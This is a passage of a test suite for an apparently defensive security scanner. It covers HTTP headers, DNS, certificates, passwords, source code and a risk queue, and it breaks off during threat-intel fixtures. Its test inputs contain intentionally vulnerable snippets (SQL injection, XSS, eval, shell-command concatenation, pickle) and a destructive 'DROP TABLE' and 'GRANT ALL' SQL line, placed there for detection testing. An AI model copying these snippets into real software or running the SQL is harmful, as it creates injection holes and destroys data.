/*
 * Copyright (c) 2026 DARK IBRAHIM. All rights reserved.
 * Project: SafePhone BD.
 * License: Proprietary - See LICENSE.
 * Unauthorized redistribution and commercial use are prohibited.
 */

// Phase 08 web tool tests — run after `node build.mjs`.
import { readFileSync } from "node:fs";
import { analyzeHeaders, analyzeDnsRecords, analyzeFileMetadata, compareHash, redact } from "./dist/tools.js";
import { analyzeCertificate, parseCertificate, pemToDer } from "./dist/cert.js";
import { analyzePassword } from "./dist/password.js";
import { buildRiskQueue, queueToResult, priorityScore, validateFinding } from "./dist/priority.js";
import { analyzeSource, detectLanguage, parseManifest, SUPPORTED } from "./dist/source.js";
import {
  IntelStore, correlateDomain, correlateHash, correlateManifests,
  createIntelApi, cvss31BaseScore, cvssBand, detectDatasetFormat,
  matchDependencies, parseCveId, parseDataset, pinnedVersion,
  sha256Hex, verifyDatasetIntegrity, versionInRange, compareVersions,
} from "./dist/intel.js";
import {
  buildPurl, collectSbomComponents, generateSbom,
  validateCycloneDx, validateSpdx,
} from "./dist/sbom.js";
import {
  ForensicsStore, analyzeApk, analyzeForensicFile, normalizeUtc,
  parseArchiveStructure, parseAxmlManifest, parseElfHeader, parseExif,
  parsePdfInfo, parsePeHeader, sha256Bytes, sha512Bytes, shannonEntropy,
} from "./dist/forensics.js";
import {
  analyzeSupplyChain, analyzeWorkflow, buildGraph, classifyLicense,
  collectSupplyComponents, diffInventories, generateSupplySbom,
  inventoryCsv, parseLockfile, supplyReportMarkdown,
  tryParseSbomImport, typosquatCandidate, verifyPackageIntegrity,
} from "./dist/supply.js";
import {
  FIRST_PARTY_PLUGINS, PluginStore, buildPluginWorkerSource,
  canonicalSignaturePayload, compareSemver, firstPartyCatalog,
  gatePluginInput, pluginCodeHash, runFirstPartyPlugin,
  runPluginPackage, validateManifest, validatePackage,
  validatePluginOutput, verifyPackageSignature,
} from "./dist/plugins.js";
import { Worker as NodeWorker } from "node:worker_threads";
import {
  FRAMEWORKS, RiskStore, attackForFinding, canPerform,
  controlsForFinding, riskReportData, riskReportMarkdown,
  riskScore, RISK_REPORT_KINDS,
} from "./dist/risk.js";
import {
  RESEARCH_REPORT_KINDS, ResearchStore, baselineDrift,
  builtinRuleCatalog, compareSnapshots, correlateIndicators,
  diffRules, evaluateRule, exportRulePack, importRulePack,
  researchReportData, researchReportMarkdown, rsRegexProblem,
  runRuleRegression, runRules, validateRule,
} from "./dist/research.js";
import {
  SOC_BUILTIN_PLAYBOOKS, SOC_REPORT_KINDS, SocStore, socCan,
  socReportData, socReportMarkdown, socValidateEventInput,
  socValidatePlaybook,
} from "./dist/soc.js";
import {
  IdentityStore, PBKDF2_ITERATIONS, base32Decode, base32Encode,
  hotpCode, identityCapabilities, identityReportData,
  identityReportMarkdown, identityRoleCan, pbkdf2Hex, totpCode,
  totpVerify, validateJwtClaims,
} from "./dist/identity.js";
import {
  ALGORITHM_POLICY, CryptoKeyStore, PQC_READINESS, aesGcmDecrypt,
  aesGcmEncrypt, algorithmStatus, auditCryptoCode, auditKeyRegistry,
  benchmarkCrypto, bytesToHex, canonicalJson, cryptoCapabilities,
  cryptoReportData, cryptoReportMarkdown, ed25519Supported,
  generateAesKey, hashText, hexToBytes, hkdfBytes, parseEnvelope,
  parseSha256Sums, passwordDecrypt, passwordEncrypt, pbkdf2Bytes,
  signEvidenceManifest, signManifest, signReleaseManifest,
  signText, generateEcdsaKeyPair, verifyPluginSignature,
  verifySignedManifest, verifyTextWithSpki,
} from "./dist/crypto.js";
import {
  NETWORK_LIMITATIONS, NetworkStore, RESOLVER_TABLE, analyzeDnsZone,
  analyzeNetworkConfig, analyzeResolverConfig, analyzeTlsCertificates,
  analyzeTlsConfig, checkTargetSafety, classifyIpv4, classifyIpv6,
  hostnameMatches, isEncodedIpv4, netFindingsToResult,
  netFindingsToSocEvents, networkReportData, networkReportMarkdown,
  parseDnsRecords, parsePemChain, passiveChecklist,
  segmentationRecommendations, simulateNetworkPolicy,
  validateRedirectChain,
} from "./dist/network.js";
import {
  EXAMPLE_YARA_RULES, MALWARE_LIMITATIONS, ThreatHuntStore,
  analyzeArchiveDeep, analyzeMalwareFile, analyzeScriptIndicators,
  classifyMalware, detectMalwareFormat, exportYaraPack,
  extractStrings, importYaraPack, malFindingsToResult,
  malFindingsToSocEvents, malwareReportData, malwareReportMarkdown,
  parseDexHeader, parseElfDetailed, parseMachO, parsePeDetailed,
  parseYaraSubset, scanYaraSubset,
} from "./dist/malware.js";
import {
  CLOUD_LIMITATIONS, CloudStore, analyzeCloudText, analyzeImageArchive,
  analyzeImageSbom, cloudFindingsToResult, cloudFindingsToSocEvents,
  cloudReportData, cloudReportMarkdown, detectCloudFormat,
  parseDockerfile, parseImageRef, parseTar, parseTerraform,
  parseYamlDocuments, scanSecrets,
} from "./dist/cloud.js";
import {
  ACTION_CATALOG, AUTOMATION_LIMITATIONS, AutomationStore,
  BUILTIN_WORKFLOWS, automationReportData, automationReportMarkdown,
  createAutomationApi, evaluateCondition, exportWorkflow,
  importWorkflow, validateWorkflow,
} from "./dist/automation.js";
import {
  LAB_CATEGORIES, LAB_LIMITATIONS, LAB_TEST_CASES, LabStore, labCan,
  labReportCsv, labReportData, labReportMarkdown, syntheticFixture,
  validateCustomTestCase,
} from "./dist/lab.js";
import {
  DevWorkspace, SafePhoneSdk, buildDevReport, classifyFile,
  contentHash, devReportCsv, devReportHtml, devReportSarif,
  evaluateGate, exampleCustomRule, highlightLine, localApiOpenApi,
  testCustomRule, validateConfig, validateCustomRule,
} from "./dist/devws.js";
import {
  VERSION_ROWS, compareVersions as compareReleaseVersions,
  releaseSummary, validateGateReportData,
  validateReleaseManifestData, verifyUpdateManifestWeb,
} from "./dist/release.js";
import {
  ENTERPRISE_LIMITATIONS, EnterpriseStore, entSha256, resolveActor,
} from "./dist/enterprise.js";
import {
  SI_KINDS, SI_LIMITATIONS, SecurityIntelligenceStore, siCan,
  siForecastSeries, siReportData, siReportMarkdown,
} from "./dist/secintel.js";
import {
  FLEET_LIMITATIONS, FleetClient, summarizeFleet, validateServerUrl,
} from "./dist/fleet.js";
import {
  DR_LIMITATIONS, DrClient, PendingSyncQueue, RISK_REGISTER,
  SERVICE_CATALOG, summarizeDr, validateDrServerUrl,
} from "./dist/dr.js";
import { UI } from "./dist/i18n.js";
import { UI2 } from "./dist/i18n-ui.js";

let passed = 0, failed = 0;
function check(name, cond) {
  if (cond) { passed++; console.log(`OK   ${name}`); }
  else { failed++; console.log(`FAIL ${name}`); }
}
function throws(name, fn) {
  try { fn(); check(name, false); } catch { check(name, true); }
}
const ids = (r) => r.findings.map((f) => f.findingId);

/* Headers */
const weak = analyzeHeaders("HTTP/2 200\ncontent-type: text/html\nserver: Apache/2.4.1\nset-cookie: session=abc; Path=/");
check("headers: missing HSTS/CSP/XFO flagged",
  ["HDR-001", "HDR-003", "HDR-007"].every((id) => ids(weak).includes(id)));
check("headers: cookie flags flagged", ids(weak).includes("HDR-011"));
check("headers: server version info", ids(weak).includes("HDR-013"));
const strong = analyzeHeaders([
  "strict-transport-security: max-age=31536000; includeSubDomains",
  "content-security-policy: default-src 'self'; frame-ancestors 'none'; base-uri 'none'; object-src 'none'",
  "x-content-type-options: nosniff",
  "referrer-policy: strict-origin-when-cross-origin",
  "permissions-policy: camera=(), microphone=()",
  "cross-origin-opener-policy: same-origin",
  "cross-origin-resource-policy: same-origin",
  "cache-control: private, no-store",
  "set-cookie: __Host-session=abc; Secure; HttpOnly; SameSite=Lax; Path=/",
].join("\n"));
check("headers: strong set has no findings", strong.findings.length === 0);

/* Web configuration assessment (CORS / cookie depth / CSP depth / cache) */
const corsWild = analyzeHeaders(
  "access-control-allow-origin: *\naccess-control-allow-credentials: true");
check("cors: wildcard+credentials flagged HIGH",
  corsWild.findings.some((f) => f.findingId === "HDR-015" && f.severity === "HIGH"));
const corsNull = analyzeHeaders(
  "access-control-allow-origin: null\naccess-control-allow-credentials: true");
check("cors: null origin+credentials flagged", ids(corsNull).includes("HDR-016"));
const corsNoVary = analyzeHeaders(
  "access-control-allow-origin: https://app.example.com\naccess-control-allow-credentials: true");
check("cors: credentialed without Vary flagged", ids(corsNoVary).includes("HDR-017"));
const corsWildMethod = analyzeHeaders([
  "access-control-allow-origin: https://app.example.com",
  "access-control-allow-credentials: true",
  "access-control-allow-methods: *",
  "vary: Origin",
].join("\n"));
check("cors: wildcard methods+credentials flagged", ids(corsWildMethod).includes("HDR-018"));
const corsGood = analyzeHeaders([
  "access-control-allow-origin: https://app.example.com",
  "access-control-allow-credentials: true",
  "access-control-allow-methods: GET, POST",
  "vary: Origin",
].join("\n"));
check("cors: allow-listed credentialed config clean of CORS findings",
  !ids(corsGood).some((id) => ["HDR-015", "HDR-016", "HDR-017", "HDR-018"].includes(id)));
const cookieDepth = analyzeHeaders([
  "set-cookie: __Host-session=abc; HttpOnly; SameSite=Lax; Domain=example.com; Path=/app",
  "set-cookie: track=1; Secure; HttpOnly; SameSite=Lax; Domain=com; Max-Age=99999999",
  "set-cookie: part=1; HttpOnly; SameSite=None; Partitioned",
].join("\n"));
check("cookie: __Host- prefix violation flagged", ids(cookieDepth).includes("HDR-019"));
check("cookie: overly broad Domain flagged", ids(cookieDepth).includes("HDR-020"));
check("cookie: Max-Age over 400 days flagged", ids(cookieDepth).includes("HDR-021"));
check("cookie: Partitioned without Secure flagged", ids(cookieDepth).includes("HDR-022"));
check("cookie: values never in evidence",
  !JSON.stringify(cookieDepth).includes("track=1") && !JSON.stringify(cookieDepth).includes("part=1"));
const cspDepth = analyzeHeaders(
  "content-security-policy: default-src 'self'; script-src 'self' data: http://cdn.example.com");
check("csp: data: script source flagged", ids(cspDepth).includes("HDR-023"));
check("csp: http: script source flagged", ids(cspDepth).includes("HDR-024"));
check("csp: missing base-uri flagged", ids(cspDepth).includes("HDR-025"));
const reportOnly = analyzeHeaders(
  "content-security-policy-report-only: default-src 'self'");
check("csp: report-only flagged", ids(reportOnly).includes("HDR-026"));
const preloadBad = analyzeHeaders(
  "strict-transport-security: max-age=86400; preload");
check("hsts: preload without includeSubDomains flagged", ids(preloadBad).includes("HDR-027"));
const cacheBad = analyzeHeaders(
  "cache-control: public, s-maxage=600\nset-cookie: session=abc; Secure; HttpOnly; SameSite=Lax");
check("cache: public caching with Set-Cookie flagged HIGH",
  cacheBad.findings.some((f) => f.findingId === "HDR-028" && f.severity === "HIGH"));
const legacy = analyzeHeaders("x-xss-protection: 1; mode=block");
check("config: legacy X-XSS-Protection flagged", ids(legacy).includes("HDR-029"));
check("config: missing isolation headers INFO",
  legacy.findings.some((f) => f.findingId === "HDR-030" && f.severity === "INFO"));
const coopBad = analyzeHeaders("cross-origin-opener-policy: unsafe-none");
check("config: COOP unsafe-none flagged", ids(coopBad).includes("HDR-031"));
check("config: result details carry cookie/cors state",
  corsGood.details.cors === "present" && strong.details.cookieCount === "1");
const cspBad = analyzeHeaders("content-security-policy: default-src * 'unsafe-inline' 'unsafe-eval'");
check("headers: CSP wildcard+inline+eval flagged",
  ["HDR-004", "HDR-005", "HDR-006"].every((id) => ids(cspBad).includes(id)));
throws("headers: empty rejected", () => analyzeHeaders("  "));
throws("headers: garbage rejected", () => analyzeHeaders("hello world"));

/* DNS records */
const dnsBad = analyzeDnsRecords("v=spf1 +all\nv=DMARC1; p=none");
check("dns: +all and p=none flagged", ids(dnsBad).includes("DNS-001") && ids(dnsBad).includes("DNS-006"));
const dnsGood = analyzeDnsRecords("v=spf1 include:_spf.example.com -all\nv=DMARC1; p=reject; rua=mailto:d@example.com");
check("dns: good records clean", dnsGood.findings.length === 0);
throws("dns: non-record rejected", () => analyzeDnsRecords("hello"));

/* Certificate */
const pem2048 = readFileSync(new URL("./test-fixtures/cert-rsa2048.pem", import.meta.url), "utf8");
const info = parseCertificate(pemToDer(pem2048));
check("cert: subject/issuer parsed", info.subject.includes("CN=example.com") && info.issuer.includes("CN=example.com"));
check("cert: SAN parsed", info.san.includes("example.com") && info.san.includes("www.example.com"));
check("cert: RSA 2048 bits", info.keyAlgorithm === "RSA" && info.keyBits === 2048);
const certResult = analyzeCertificate(pem2048);
check("cert: self-signed flagged", ids(certResult).includes("CERT-004"));
const expired = analyzeCertificate(pem2048, new Date(Date.now() + 400 * 86400000));
check("cert: expired flagged", ids(expired).includes("CERT-001"));
const pem1024 = readFileSync(new URL("./test-fixtures/cert-rsa1024.pem", import.meta.url), "utf8");
check("cert: weak RSA flagged", ids(analyzeCertificate(pem1024)).includes("CERT-006"));
throws("cert: garbage rejected", () => analyzeCertificate("not a cert"));
throws("cert: private key refused", () =>
  analyzeCertificate("-----BEGIN PRIVATE KEY-----\nAAAA\n-----END PRIVATE KEY-----"));

/* Source analyzer */
const php = analyzeSource(
  "<?php\n$password = 'supersecret123';\nmysql_query(\"SELECT * FROM u WHERE id=\" . $_GET['id']);\necho $_GET['name'];",
  "php", "test.php");
check("source php: secret+sqli+xss flagged",
  ["SRC-001", "SRC-010", "SRC-015"].every((id) => ids(php).includes(id)));
check("source php: secret redacted in evidence",
  !JSON.stringify(php).includes("supersecret123"));
check("source php: line numbers present",
  php.findings.every((f) => typeof f.reference.line === "number"));
const js = analyzeSource(
  "const api_key = 'abcdef123456';\nel.innerHTML = userInput;\ndb.query(`SELECT * FROM t WHERE id=${id}`);\neval(code);",
  "javascript", "a.js");
check("source js: secret+xss+sqli+eval flagged",
  ["SRC-001", "SRC-021", "SRC-022", "SRC-020"].every((id) => ids(js).includes(id)));
const py = analyzeSource(
  "import os, pickle\nos.system('ls ' + name)\ndata = pickle.loads(blob)\ncursor.execute(f\"SELECT * FROM t WHERE id={uid}\")",
  "python", "a.py");
check("source python: command+pickle+sqli flagged",
  ["SRC-031", "SRC-032", "SRC-030"].every((id) => ids(py).includes(id)));
const sql = analyzeSource("DROP TABLE users;\nGRANT ALL ON *.* TO 'x'@'%';", "sql", "a.sql");
check("source sql: drop+grant flagged", ids(sql).includes("SRC-040") && ids(sql).includes("SRC-041"));
const clean = analyzeSource("<?php\n$stmt = $pdo->prepare('SELECT * FROM u WHERE id = ?');\n$stmt->execute([$id]);", "php");
check("source php: prepared statement clean", clean.findings.length === 0);
throws("source: unknown language refused", () => analyzeSource("fn main() {}", "unknown"));
check("source: 16 languages supported", SUPPORTED.length === 16);
check("detect: php by content", detectLanguage("<?php echo 1;") === "php");
check("detect: python by extension", detectLanguage("x=1", "a.py") === "python");
check("detect: sql by content", detectLanguage("SELECT * FROM users") === "sql");

/* File metadata */
const elf = new Uint8Array([0x7f, 0x45, 0x4c, 0x46, 2, 1, 1, 0]);
const disguised = analyzeFileMetadata("photo.jpg", 1234, "image/jpeg", elf);
check("file: ELF named .jpg flagged HIGH",
  disguised.findings[0]?.findingId === "BIN-001" && disguised.findings[0]?.severity === "HIGH");
const doubleExt = analyzeFileMetadata("photo.jpg.apk", 1234, "", new Uint8Array([0x50, 0x4b, 3, 4]));
check("file: zip/apk type detected", doubleExt.details.detectedType.includes("ZIP"));
const png = analyzeFileMetadata("pic.png", 10, "image/png",
  new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]));
check("file: real PNG clean", png.findings.length === 0);

/* Hash compare + redaction */
check("hash: match", compareHash("abcd", "ABCD") === "match");
check("hash: mismatch", compareHash("abcd", "abce") === "mismatch");
check("hash: malformed", compareHash("abcd", "xyz") === "malformed");
check("redact: password hidden", !redact("password=hunter2secret").includes("hunter2"));
check("redact: aws key hidden", !redact("AKIAIOSFODNN7EXAMPLE").includes("AKIA"));

/* i18n parity */
for (const [name, table] of [["UI", UI], ["UI2", UI2]]) {
  const bad = Object.entries(table).filter(([, v]) => !v.bn || !v.en);
  check(`i18n ${name}: BN/EN parity (${Object.keys(table).length} keys)`, bad.length === 0);
}

/* Security / PWA static checks */
const mainSrc = readFileSync(new URL("./src/main.ts", import.meta.url), "utf8");
check("security: no innerHTML in main", !/\.innerHTML\s*=/.test(mainSrc));
const indexHtml = readFileSync(new URL("./index.html", import.meta.url), "utf8");
check("security: CSP present, no unsafe-inline script",
  indexHtml.includes("Content-Security-Policy") && !indexHtml.includes("script-src 'unsafe-inline'"));
check("security: CSP connect-src limited to DoH",
  indexHtml.includes("connect-src 'self' https://cloudflare-dns.com https://dns.google"));
const manifest = JSON.parse(readFileSync(new URL("./public/manifest.webmanifest", import.meta.url), "utf8"));
check("pwa: manifest fields", Boolean(manifest.name && manifest.start_url && manifest.display
  && manifest.icons?.some((i) => i.sizes === "192x192")
  && manifest.icons?.some((i) => i.sizes === "512x512")));
const sw = readFileSync(new URL("./public/sw.js", import.meta.url), "utf8");
check("pwa: SW caches shell, same-origin only",
  sw.includes("caches.open") && sw.includes("url.origin !== self.location.origin"));
check("pwa: SW asset list covers new modules",
  ["tools.js", "cert.js", "password.js", "priority.js", "source.js", "i18n-ui.js"].every((a) => sw.includes(a)));
/* Contrast: accent-text #e05252 and muted #b8b8bc on #0a0a0b, text #f2f2f2 */
function luminance(hex) {
  const c = [1, 3, 5].map((i) => parseInt(hex.slice(i, i + 2), 16) / 255)
    .map((v) => (v <= 0.03928 ? v / 12.92 : ((v + 0.055) / 1.055) ** 2.4));
  return 0.2126 * c[0] + 0.7152 * c[1] + 0.0722 * c[2];
}
function contrast(a, b) {
  const [l1, l2] = [luminance(a), luminance(b)].sort((x, y) => y - x);
  return (l1 + 0.05) / (l2 + 0.05);
}
check(`a11y: text contrast ${contrast("#f2f2f2", "#0a0a0b").toFixed(1)}:1 >= 4.5`,
  contrast("#f2f2f2", "#0a0a0b") >= 4.5);
check(`a11y: muted contrast ${contrast("#b8b8bc", "#0a0a0b").toFixed(1)}:1 >= 4.5`,
  contrast("#b8b8bc", "#0a0a0b") >= 4.5);
check(`a11y: accent-text contrast ${contrast("#e05252", "#0a0a0b").toFixed(1)}:1 >= 4.5`,
  contrast("#e05252", "#0a0a0b") >= 4.5);

/* Password strength checker (offline, privacy-first) */
const pwCommon = analyzePassword("123456");
check("password: very common flagged CRITICAL",
  pwCommon.findings.some((f) => f.findingId === "PWD-001" && f.severity === "CRITICAL"));
check("password: common score very weak", pwCommon.summary.score < 25);
const pwVariant = analyzePassword("Password123!");
check("password: common-word variant flagged", ids(pwVariant).includes("PWD-002"));
const pwL33t = analyzePassword("p@ssw0rd");
check("password: l33t common flagged", ids(pwL33t).includes("PWD-001") || ids(pwL33t).includes("PWD-002"));
const pwMobile = analyzePassword("01712345678");
check("password: BD mobile pattern flagged HIGH",
  pwMobile.findings.some((f) => f.findingId === "PWD-003" && f.severity === "HIGH"));
const pwShort = analyzePassword("Xk9#m");
check("password: too short flagged CRITICAL", ids(pwShort).includes("PWD-004"));
const pwWalk = analyzePassword("qwertyuiop99");
check("password: keyboard walk flagged", ids(pwWalk).includes("PWD-007") || ids(pwWalk).includes("PWD-002"));
const pwSeq = analyzePassword("Zxmnop1357!q");
check("password: sequence flagged", ids(pwSeq).includes("PWD-008"));
const pwRepeat = analyzePassword("Kkkkk9#mQ2$v");
check("password: repeat flagged", ids(pwRepeat).includes("PWD-009"));
const pwStrong = analyzePassword("Xk9#mQ2$vL8pRw4!zN");
check("password: strong random has no weakness findings",
  pwStrong.findings.every((f) => f.severity === "INFO"));
check("password: strong score >= 80", pwStrong.summary.score >= 80);
const pwPhrase = analyzePassword("correct horse battery staple river");
check("password: long passphrase no HIGH/CRITICAL",
  pwPhrase.findings.every((f) => f.severity !== "HIGH" && f.severity !== "CRITICAL"));
check("password: passphrase score strong", pwPhrase.summary.score >= 65);
const secret = "Xk9#mQ2$vL8pRw4!zN";
const pwPrivacy = analyzePassword(secret);
check("password: value never in result JSON", !JSON.stringify(pwPrivacy).includes(secret));
const pwPrivacy2 = analyzePassword("01712345678");
check("password: weak value never in result JSON",
  !JSON.stringify(pwPrivacy2).includes("01712345678"));
check("password: breach check honestly not performed",
  String(pwStrong.details.breachCheck).includes("not performed"));
throws("password: empty input rejected", () => analyzePassword(""));
throws("password: oversized input rejected", () => analyzePassword("a".repeat(300)));

/* Risk Prioritization Queue (fix-first across tools) */
const mkFinding = (over = {}) => ({
  findingId: "HDR-001", scannerId: "web-headers", category: "http-header",
  severity: "MEDIUM", confidence: 90,
  reference: { kind: "header", value: "pasted headers" },
  evidence: "example evidence",
  explanation: { bn: "ব্যাখ্যা", en: "Explanation" },
  remediation: { bn: "ঠিক করুন", en: "Fix it" },
  engineVersion: "1.0.0", ...over,
});
const mkResult = (findings) => ({
  schemaVersion: "1.0.0", scannerId: "test", engineVersion: "1.0.0", findings,
});

// Critical before low, across real tools
const qReal = buildRiskQueue([
  analyzeHeaders("access-control-allow-origin: *\naccess-control-allow-credentials: true"),
  analyzePassword("123456"),
]);
check("queue: critical password ranks before header findings",
  qReal.groups[0].items[0].finding.findingId === "PWD-001"
  && qReal.groups[0].score >= 80);
check("queue: scores strictly non-increasing down the queue",
  qReal.items.every((it, i, arr) => i === 0 || arr[i - 1].priority.score >= it.priority.score));
// Confidence tie-break within a band
const qConf = buildRiskQueue([mkResult([
  mkFinding({ findingId: "HDR-001", confidence: 50, evidence: "a" }),
  mkFinding({ findingId: "HDR-003", confidence: 100, evidence: "b",
    remediation: { bn: "অন্য", en: "Other fix" } }),
])]);
check("queue: higher confidence first within same severity",
  qConf.items[0].finding.findingId === "HDR-003");
// Formula boundaries: bands never cross; min 0, max 99
check("queue: formula max is 99 (critical+conf+exposure+recurrence)",
  priorityScore(mkFinding({ severity: "CRITICAL", confidence: 100, category: "password" }), 3) === 99);
check("queue: formula min is 0 (info, no confidence, no exposure)",
  priorityScore(mkFinding({ severity: "INFO", confidence: 0, category: "misc",
    reference: { kind: "device", value: "x" } })) === 0);
check("queue: weakest CRITICAL still outranks strongest HIGH",
  priorityScore(mkFinding({ severity: "CRITICAL", confidence: 0, category: "misc",
    reference: { kind: "device", value: "x" } }))
  > priorityScore(mkFinding({ severity: "HIGH", confidence: 100, category: "cors" }), 5));
check("queue: strongest LOW still below weakest MEDIUM",
  priorityScore(mkFinding({ severity: "LOW", confidence: 100, category: "cors" }), 5)
  < priorityScore(mkFinding({ severity: "MEDIUM", confidence: 0, category: "misc",
    reference: { kind: "device", value: "x" } })));
// Deduplication across runs/tools
const dup = mkFinding({});
const qDup = buildRiskQueue([mkResult([dup]), mkResult([{ ...dup, scannerId: "other-tool" }])]);
check("queue: identical findings deduplicated with occurrence count",
  qDup.items.length === 1 && qDup.items[0].priority.occurrences === 2
  && qDup.stats.duplicatesRemoved === 1);
check("queue: dedup merges scanner ids",
  qDup.items[0].scanners.includes("web-headers") && qDup.items[0].scanners.includes("other-tool"));
const qNoDup = buildRiskQueue([mkResult([
  mkFinding({ evidence: "cookie A" }), mkFinding({ evidence: "cookie B" }),
])]);
check("queue: same rule different evidence not deduplicated", qNoDup.items.length === 2);
// Grouping by identical remediation
const sqlFix = { bn: "Prepared statement ব্যবহার করুন।", en: "Use prepared statements / parameterized queries." };
const qGroup = buildRiskQueue([mkResult([
  mkFinding({ findingId: "SRC-010", category: "sql-injection", severity: "HIGH",
    reference: { kind: "source", value: "a.php", line: 3 }, evidence: "query a", remediation: sqlFix }),
  mkFinding({ findingId: "SRC-022", category: "sql-injection", severity: "HIGH",
    reference: { kind: "source", value: "b.js", line: 7 }, evidence: "query b", remediation: sqlFix }),
  mkFinding({ findingId: "HDR-001", evidence: "hsts" }),
])]);
check("queue: same remediation grouped into one fix action",
  qGroup.groups.length === 2
  && qGroup.groups.some((g) => g.items.length === 2));
check("queue: group why explains shared fix in BN and EN",
  qGroup.groups.find((g) => g.items.length === 2).why.en.includes("share this one fix")
  && qGroup.groups.find((g) => g.items.length === 2).why.bn.length > 0);
check("queue: ranks are 1..n in order",
  qGroup.groups.every((g, i) => g.rank === i + 1));
// Empty input
for (const empty of [[], null, {}, [mkResult([])]]) {
  const q = buildRiskQueue(empty);
  check("queue: empty input gives empty queue",
    q.groups.length === 0 && q.items.length === 0 && q.stats.actionable === 0);
}
// Malformed rejection
const qBad = buildRiskQueue([mkResult([
  mkFinding({}),
  mkFinding({ severity: "SEVERE" }),
  mkFinding({ confidence: 101 }),
  mkFinding({ confidence: -1 }),
  mkFinding({ explanation: { en: "only english" } }),
  mkFinding({ findingId: "not-an-id" }),
  null, "junk", 42,
])]);
check("queue: malformed findings rejected, valid kept",
  qBad.items.length === 1 && qBad.stats.rejected === 8);
check("queue: validateFinding rejects non-object", validateFinding(null) === null);
// Secret redaction preserved through the queue
const qSecret = buildRiskQueue([mkResult([
  mkFinding({ evidence: "password=SuperSecret123 in config",
    reference: { kind: "url", value: "https://example.com/?token=abcdef123456" } }),
]), analyzePassword("01712345678")]);
check("queue: secret values never in queue JSON",
  !JSON.stringify(qSecret).includes("SuperSecret123")
  && !JSON.stringify(qSecret).includes("01712345678"));
// Effort hints
const qEffort = buildRiskQueue([mkResult([
  mkFinding({ category: "http-header", evidence: "h" }),
  mkFinding({ findingId: "SRC-010", category: "sql-injection", evidence: "s",
    reference: { kind: "source", value: "a.php" },
    remediation: { bn: "কোড বদলান", en: "Change code" } }),
  mkFinding({ findingId: "TLS-001", category: "certificate", evidence: "c",
    reference: { kind: "certificate", value: "example.com" },
    remediation: { bn: "নবায়ন", en: "Renew" } }),
])]);
const effortOf = (id) => qEffort.items.find((i) => i.finding.findingId === id).priority.effort;
check("queue: effort hints header=quick source=deeper cert=moderate",
  effortOf("HDR-001") === "quick" && effortOf("SRC-010") === "deeper"
  && effortOf("TLS-001") === "moderate");
// Deterministic order
const order1 = buildRiskQueue([mkResult([mkFinding({}), mkFinding({ findingId: "HDR-003", evidence: "x" })])])
  .items.map((i) => i.finding.findingId).join(",");
const order2 = buildRiskQueue([mkResult([mkFinding({ findingId: "HDR-003", evidence: "x" }), mkFinding({})])])
  .items.map((i) => i.finding.findingId).join(",");
check("queue: deterministic order regardless of input order", order1 === order2);
// queueToResult shared-schema export
const qResult = queueToResult(qReal);
check("queue: export is shared-schema result with priority annotation",
  qResult.schemaVersion === "1.0.0" && qResult.scannerId === "web-risk-priority"
  && qResult.findings.every((f) => f.priority && typeof f.priority.score === "number"
    && f.priority.rank >= 1 && f.priority.why.bn && f.priority.why.en));
check("queue: export findings in fix-first order",
  qResult.findings.every((f, i, arr) => i === 0 || arr[i - 1].priority.score >= f.priority.score));


/* Phase 16 — Threat Intelligence & Vulnerability Intelligence.
 * Fixtures: CVE-2021-44228 (Log4Shell) with accurate public metadata,
 * plus clearly synthetic TEST records. Shipped dataset stays empty. */

// SHA-256 integrity (FIPS 180-4 vectors)
check("intel: sha256 empty vector",
  sha256Hex("") === "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855");
check("intel: sha256 abc vector",
  sha256Hex("abc") === "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad");
check("intel: integrity match/mismatch/malformed",
  verifyDatasetIntegrity("abc", sha256Hex("abc")) === "match"
  && verifyDatasetIntegrity("abc", sha256Hex("abd")) === "mismatch"
  && verifyDatasetIntegrity("abc", "xyz") === "malformed");

// CVE parsing + CVSS bands + vector scoring
check("intel: CVE id valid/invalid",
  parseCveId("CVE-2021-44228")?.id === "CVE-2021-44228"
  && parseCveId("cve-2021-44228")?.year === 2021
  && parseCveId("CVE-21-44228") === null
  && parseCveId("CVE-2021-442") === null
  && parseCveId("GHSA-jfh8-c2jp-5v3q") === null
  && parseCveId(42) === null);
check("intel: CVSS band boundaries",
  cvssBand(0) === "INFO" && cvssBand(0.1) === "LOW" && cvssBand(3.9) === "LOW"
  && cvssBand(4.0) === "MEDIUM" && cvssBand(6.9) === "MEDIUM"
  && cvssBand(7.0) === "HIGH" && cvssBand(8.9) === "HIGH"
  && cvssBand(9.0) === "CRITICAL" && cvssBand(10) === "CRITICAL");
check("intel: CVSS 3.1 vector Log4Shell = 10.0",
  cvss31BaseScore("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H") === 10);
check("intel: CVSS 3.1 vector unchanged-scope high = 9.8",
  cvss31BaseScore("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H") === 9.8);
check("intel: CVSS malformed vector rejected",
  cvss31BaseScore("CVSS:3.1/AV:X") === null
  && cvss31BaseScore("not a vector") === null
  && cvss31BaseScore("CVSS:2.0/AV:N") === null);

// Version comparison + ranges (edges + false positives)
check("intel: version compare incl prerelease",
  compareVersions("2.14.1", "2.15.0") < 0
  && compareVersions("2.15.0", "2.15.0") === 0
  && compareVersions("1.0.0-alpha", "1.0.0") < 0
  && compareVersions("v1.2", "1.2.0") === 0
  && compareVersions("10.0", "9.9") > 0);
check("intel: range edges introduced inclusive, fixed exclusive",
  versionInRange("2.0.0", { introduced: "2.0.0", fixed: "2.15.0" })
  && versionInRange("2.14.1", { introduced: "2.0.0", fixed: "2.15.0" })
  && !versionInRange("2.15.0", { introduced: "2.0.0", fixed: "2.15.0" })
  && !versionInRange("1.9.9", { introduced: "2.0.0", fixed: "2.15.0" })
  && versionInRange("1.2.3", { lastAffected: "1.2.3" })
  && !versionInRange("1.2.4", { lastAffected: "1.2.3" })
  && !versionInRange("1.0.0", {}));
check("intel: unpinned specs never pinned",
  pinnedVersion("^1.2.3") === null && pinnedVersion("*") === null
  && pinnedVersion(">=1.0.0") === null && pinnedVersion("latest") === null
  && pinnedVersion("1.2.3") === "1.2.3" && pinnedVersion("==1.2.3") === "1.2.3"
  && pinnedVersion("v1.2.3") === "1.2.3");

// OSV importer (Log4Shell GHSA fixture, accurate metadata)
const osvLog4j = JSON.stringify({
  id: "GHSA-jfh8-c2jp-5v3q",
  aliases: ["CVE-2021-44228"],
  summary: "Remote code injection in Log4j",
